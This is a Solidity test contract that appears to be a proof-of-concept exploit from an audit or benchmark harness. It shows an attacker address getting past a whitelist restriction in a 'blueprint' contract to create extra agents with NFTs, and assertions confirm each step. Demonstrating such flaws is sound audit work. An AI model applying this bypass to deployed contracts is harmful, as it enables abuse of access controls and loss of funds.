// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L15_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = address(0xB0B);
        nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        for (uint256 i = 1; i <= 4; i++) {
            nft.mint(attacker, i);
        }

        _firstWhitelistAgent();
        _bypassSecondAgent();
        _moreAgents();

        assertEq(blueprint.totalDeploymentRequest(), 4, "expected four agent requests");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "whitelist status should remain Pickup");
    }

    function _firstWhitelistAgent() private {
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(1)), "proposal1", address(0), "server", 1
        );
        assertEq(blueprint.totalDeploymentRequest(), 1, "first whitelist agent failed");
    }

    function _bypassSecondAgent() private {
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(2)), "proposal2", address(0), "server", 2
        );

        vm.startPrank(attacker);
        bool ok = _bypass("whitelistPickupCreatesAgentViaNFT", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertEq(blueprint.totalDeploymentRequest(), 2, "second agent not created");
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "NFT 2 not marked used");
    }

    function _moreAgents() private {
        vm.startPrank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(3)), "proposal3", address(0), "server", 3);
        blueprint.createAgentWithNFT(bytes32(uint256(4)), "proposal4", address(0), "server", 4);
        vm.stopPrank();
    }
}
